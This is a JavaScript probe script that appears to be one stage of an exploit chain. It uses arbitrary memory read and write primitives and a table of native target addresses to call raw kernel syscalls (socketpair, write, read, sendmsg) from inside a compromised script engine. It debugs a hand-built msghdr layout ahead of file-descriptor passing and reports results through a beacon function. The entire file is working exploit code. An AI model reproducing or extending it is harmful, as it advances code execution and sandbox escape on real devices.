// probe365 — isolate the sendmsg EFAULT.
// R0 socketpair; R1 write(sv0); R2 read(sv1); R3 sendmsg with iov only (no cmsg).
//   w=2,r=2,sm=2 -> socket + msghdr are fine; the SCM_RIGHTS cmsg layout was wrong
//   w=2,r=2,sm=EFAULT -> msghdr layout differs on this kernel
const SYS = { socketpair: 135, write: 4, read: 3, sendmsg: 28 };
let sv = 0, dat = 0, rdat = 0, iov = 0, msg = 0;
let sv0 = -1, sv1 = -1, w = -2, r = -2, sm = -2, ew = -9, er = -9, es = -9;
function poc_prepare() {
  sv = malloc(8); dat = malloc(16); rdat = malloc(16); iov = malloc(16); msg = malloc(0x40);
  for (let i = 0; i < 16; i++) { write8(dat + i, 0x41 + i); write8(rdat + i, 0); }
  for (let i = 0; i < 0x40; i++) write8(msg + i, 0);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'sp' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [{ rax: SYS.write, address: t.syscall_wrapper, args: [sv0, dat, 2], tag: 'write' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 2) return [{ rax: SYS.read, address: t.syscall_wrapper, args: [sv1, rdat, 4], tag: 'read' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  // sendmsg: iov only, no control
  write32(iov, dat); write32(iov + 4, 0); write32(iov + 8, 1); write32(iov + 12, 0);
  write32(msg, 0); write32(msg + 4, 0);
  write32(msg + 0x10, iov); write32(msg + 0x14, 0); write32(msg + 0x18, 1); write32(msg + 0x1c, 0);
  write32(msg + 0x20, 0); write32(msg + 0x24, 0); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
  return [{ rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const err = (p) => { try { return read_uint32(read_memory(Number(BigInt.asIntN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {} return false; }
  if (R === 1) { w = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); if (v[2] !== null) ew = err(v[2]); return false; }
  if (R === 2) { r = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); if (v[2] !== null) er = err(v[2]); return false; }
  sm = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); if (v[2] !== null) es = err(v[2]);
  return true;
}
function poc_finish() {
  beacon('P365', `sv=${sv0},${sv1}|w=${w}/e${ew}|r=${r}/e${er}|sm=${sm}/e${es}`);
}
